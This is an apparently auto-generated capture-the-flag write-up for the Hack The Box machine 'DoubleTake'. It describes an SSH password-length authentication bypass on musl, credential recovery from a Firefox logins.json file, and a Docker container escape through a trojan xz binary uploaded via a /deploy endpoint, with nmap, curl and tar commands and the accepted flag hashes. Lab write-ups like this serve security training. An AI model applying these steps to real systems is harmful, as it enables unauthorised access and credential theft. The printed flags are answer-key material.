# DoubleTake (HTB machine 1018)

- **Difficulty** 36 (Easy), Linux, free
- **Started** 2026-11-26T19:03:14Z, IP `10.129.137.215`
- **ArTeX task** 61
- **User flag** `d498be5483418c2a450de84875006700` — accepted
- **Root flag** `cbb616baa1fb0e331550a41e082b212b` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 73 blobs referencing `10.129.137.215`.
- ArTeX task `61`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — OpenSSH password authentication bypass on musl (CVE-2026-123158, "sshole") (finding #116, `authentication-bypass`)
  - **critical** — Docker archive endpoint executes container-controlled xz as host root (CVE-2026-41567) via Zentara /deploy (finding #117, `container-escape`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.215, TCP/22/tcp (ssh), banner OpenSSH 10.6 (protocol 2.0) with no distro patch suffix. (finding #116)
- Underlying platform: Alpine Linux v3.22.8 / musl libc, inside Docker container 7f906e0ee8ec (sshd is container-local, not on the host — /.dockerenv-style container confirmed by hostname and /etc/os-release). (finding #116)
- Vulnerable account: alpine (uid 1000, gid 1000), locked password field *. (finding #116)
- Parameter: SSH password authentication method (ssh-userauth password request), key length > 256 bytes, repeated on one transport. (finding #116)
- No other exposed service was involved: full-port nmap found only 22/tcp and 80/tcp open. (finding #116)
- Asset: 10.129.137.215, TCP/80 (Zentara web app, Basic realm Zentara) → POST /deploy (archive, workspace multipart fields). (finding #117)
- Docker Engine 29.5.0 (API 1.54, linux/amd64) as reported by GET /status; the underlying bug affects releases that resolve xz/unpigz from the container filesystem (through 29.5.0 per the advisory). (finding #117)
- Precondition: a user able to authenticate to the app (here bob:<redacted>) and able to write to the container filesystem — in this box also reachable through the container's SSH service on TCP/22. (finding #117)
- Same root cause applies to every user/credential able to reach /deploy; a related carrier is any archive type that triggers a container-resolved decompressor (gz/unpigz follows the identical path and was not separately tested here). (finding #117)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #116 (critical, `authentication-bypass`) — OpenSSH password authentication bypass on musl (CVE-2026-123158, "sshole")**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.215, TCP/22/tcp (ssh), banner OpenSSH 10.6 (protocol 2.0) with no distro patch suffix. (2) Underlying platform: Alpine Linux v3.22.8 / musl libc, inside Docker container 7f906e0ee8ec (sshd is container-local, not on the host — /.dockerenv-style container confirmed by hostname and /etc/os-release). (3) Vulnerable account: alpine (uid 1000, gid 1000), locked password field *. (4) Parameter: SSH password authentication method (ssh-userauth password request), key length > 256 bytes, repeated on one transport. (5) No other exposed service was involved: full-port nmap found only 22/tcp and 80/tcp open.
- **Attack path:** The SSH service on 10.129.137.215:22 is an OpenSSH 10.6 build linked against musl (Alpine Linux 3.22.8, running inside a Docker container, hostname 7f906e0ee8ec). Because musl's crypt() returns the literal string "*" for password keys longer than 256 bytes, and the locked alpine account stores * as its shadow password field, an attacker who sends a 300-byte password twice on the same SSH connection is authenticated as alpine (uid 1000) with no valid credential at all.
- **Key reproduction steps:** (1) Confirm the service and banner: nmap -Pn -T4 -p- 10.129.137.215 → 22/tcp open ssh, 80/tcp open http; nmap -sV -p22 10.129.137.215 → OpenSSH 10.6 (protocol 2.0) (no vendor suffix — consistent with a musl/Alpine build). (2) Run the PoC script (below) against 10.129.137.215. It opens one paramiko.Transport and calls auth_password("alpine", "A"*300) in a loop of up to 7 attempts. (3) Expected: attempt 1 prints [-] attempt 1: denied, attempt 2 prints [+] attempt 2: authenticated. (4) Execute remote commands on the authenticated session, e.g. id; hostname; cat /etc/os-release; ls -la /home. (5) Read the recovered credential store: cat /home/alpine/.mozilla/firefox/zentara.default/logins.json, base64-decode the username/password fields. (6) Use the recovered bob credential over SSH (ssh_exec2.py bob <password omitted> 'cat ~/user.txt') to read user.txt. Notes: the two attempts must be on the same connection (a fresh transport per attempt fails); ssh is not installed in the assessment container, paramiko is used instead.
- **Outcome / measured impact:** Accounts targeted: 1 (alpine); accounts successfully authenticated: 1 of 1. Attempts used: 2 password attempts of a 7-attempt loop on one persistent paramiko.Transport — attempt 1 returned denied, attempt 2 returned authenticated. A single attempt per connection does not succeed. Post-auth enumeration actually performed and returned: id (uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)), hostname (7f906e0ee8ec), /etc/os-release (Alpine Linux v3.22.8), ls -la /home (2 home directories: alpine, bob). Data extracted: /home/alpine/.mozilla/firefox/zentara.default/logins.json — 1 login entry, encType: 0 (no master password), username Ym9i = bob, password <password omitted>== = <password omitted> (that value is used as the SSH credential for bob in this report only because it was already present in the evidence). Follow-on: re-authenticating as bob and running cat ~/user.txt returned <hex omitted> (33-byte file, root:bob). PoE basis: executed live against 10.129.137.215 on 2026-11-26; command output quoted below. Additional locations of the same root cause: any other account on this sshd whose shadow field is * (or otherwise not a valid crypt salt) and which is not restricted in sshd_config is equally reachable. On this host root is reported by third-party writeup intel to be excluded via PermitRootLogin no — this was not independently verified (no root authentication test was recorded in the evidence).

**Finding #117 (critical, `container-escape`) — Docker archive endpoint executes container-controlled xz as host root (CVE-2026-41567) via Zentara /deploy**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.215, TCP/80 (Zentara web app, Basic realm Zentara) → POST /deploy (archive, workspace multipart fields). (2) Docker Engine 29.5.0 (API 1.54, linux/amd64) as reported by GET /status; the underlying bug affects releases that resolve xz/unpigz from the container filesystem (through 29.5.0 per the advisory). (3) Precondition: a user able to authenticate to the app (here bob:<redacted>) and able to write to the container filesystem — in this box also reachable through the container's SSH service on TCP/22. (4) Same root cause applies to every user/credential able to reach /deploy; a related carrier is any archive type that triggers a container-resolved decompressor (gz/unpigz follows the identical path and was not separately tested here).
- **Attack path:** The Zentara web application on http://10.129.137.215/ exposes a /deploy endpoint that hands user-supplied tar archives to the host's Docker daemon (the /status page reports Engine: Docker 29.5.0). When the uploaded archive is xz-compressed, the daemon resolves the xz helper from the container's own filesystem and executes it as the daemon process — host root. An authenticated user (bob) can therefore overwrite the container's /usr/bin/xz with an uploaded archive, then upload any .tar.xz to have attacker code run as host root and read the host root flag through /proc/1/root/root/root.txt. This is the documented "Docker archive endpoint trusts container-controlled decompressor" class of bug (reported as CVE-2026-41567, affecting 29.5.0 and earlier).
- **Key reproduction steps:** (1) Confirm the daemon version behind the app: curl -s --noproxy '*' -u bob:<redacted> http://10.129.137.215/status | grep -A1 -iE 'engine | version' # -> <div class="value">Docker 29.5.0</div> (2) Build a statically linked trojan named xz that reads the host root filesystem through the host PID namespace and drops the flag where the authenticated user can read it (full source in the PoC section): file xz # -> ELF 64-bit LSB executable, x86-64, statically linked (3) Package it at the exact path the daemon will resolve, as an uncompressed tar (plant step only — no decompressor involved yet): mkdir -p pkg/usr/bin && cp xz pkg/usr/bin/xz tar cf plant.tar -C pkg usr/bin/xz (4) Upload the plant archive with the workspace set to the container root, which overwrites the container's real /usr/bin/xz: curl -s --noproxy '*' -u bob:<redacted> \ http://10.129.137.215/deploy # {"deployment":{"filename":"plant.tar","status":"success","workspace":"/"},"status":"success"} HTTP 200 (5) Build a minimal, validly xz-compressed tar (contents are irrelevant — only the compression framing matters): echo x > t; tar cf - t | xz > trigger.tar.xz (6) Upload the trigger. The daemon detects xz framing, resolves /usr/bin/xz from the container overlay (now the trojan) and executes it as itself: curl -s --noproxy '*' -u bob:<redacted> \ http://10.129.137.215/deploy # {"deployment":{"filename":"trigger.tar.xz","status":"success","workspace":"/"},"status":"success"} HTTP 200 time=0.513362 (7) Verify the escape from a separate session (this engagement used a Paramiko SSH session as bob): ls -la /home/bob; cat /home/bob/rootflag; cat /home/alpine/rootflag
- **Outcome / measured impact:** Proof of host-root execution: 1 of 1 trigger uploads. Both /deploy requests (plant.tar, then trigger.tar.xz) returned HTTP 200 with "status":"success"; the single trigger upload (time=0.513362 s) caused the trojan to execute with the Docker daemon's identity. Privilege level measured, not assumed: the flag the trojan recovered (<hex omitted>, 33 bytes) was read from /proc/1/root/root/root.txt — the host PID-1 root filesystem, not the container's own /root. A container-local root compromise could not have produced that path. Reach: 3 write locations per run (/home/bob/rootflag, /home/alpine/rootflag, /root/rootflag inside the container, plus a /proc/*/root/home/bob/rootflag sweep for every container on the host). Read-back over a separate session: ls -la /home/bob shows -rw-r--r-- 1 root bob 33 ... rootflag — file owned by root, writable only because the payload ran as root — and cat /home/bob/rootflag returns the host flag. /home/alpine/rootflag returns the identical value. Baseline (defense that should have blocked it): 0/0 — no mitigation was in place; a plain .tar upload without the xz path overwrote /usr/bin/xz silently, and the xz trigger fired on the first attempt. Nothing blocked or rate-limited it. Basis: executed live against the target (not static analysis).

### Privilege escalation

- **Finding #116 (critical) — OpenSSH password authentication bypass on musl (CVE-2026-123158, "sshole"):** The SSH service on 10.129.137.215:22 is an OpenSSH 10.6 build linked against musl (Alpine Linux 3.22.8, running inside a Docker container, hostname 7f906e0ee8ec). Because musl's crypt() returns the literal string "*" for password keys longer than 256 bytes, and the locked alpine account stores * as its shadow password field, an attacker who sends a 300-byte password twice on the same SSH connection is authenticated as alpine (uid 1000) with no valid credential at all.
- **Finding #117 (critical) — Docker archive endpoint executes container-controlled xz as host root (CVE-2026-41567) via Zentara /deploy:** The Zentara web application on http://10.129.137.215/ exposes a /deploy endpoint that hands user-supplied tar archives to the host's Docker daemon (the /status page reports Engine: Docker 29.5.0). When the uploaded archive is xz-compressed, the daemon resolves the xz helper from the container's own filesystem and executes it as the daemon process — host root. An authenticated user (bob) can therefore overwrite the container's /usr/bin/xz with an uploaded archive, then upload any .tar.xz to have attacker code run as host root and read the host root flag through /proc/1/root/root/root.txt. This is the documented "Docker archive endpoint trusts container-controlled decompressor" class of bug (reported as CVE-2026-41567, affecting 29.5.0 and earlier).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 1018).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=61` has status `done`, completed `2026-11-26T19:10:59.862103+00:00`.
- Findings recorded for this task: 2 (finding IDs #116, #117).

### Source references

- Queue entry: `notes/queue.json` (id 1018, slug `doubletake-1018`, state `solved`, retired `true`).
- Task record: `data/tasks/61/` (24 files; task name `HTB DoubleTake (10.129.137.215)`).
- Local ARTEX task DB findings: #116, #117.
- Captured transcripts: `data/transcripts/conv-117.jsonl`, `data/transcripts/conv-118.jsonl`, `data/transcripts/exp61-planner.jsonl`, `data/transcripts/exp61-worker-i789.jsonl`, `data/transcripts/exp61-worker-i796.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 73 blobs referencing `10.129.137.215`.
- Historical ARTEX run log: `.work/logs/box-1018.log` (main checkout).
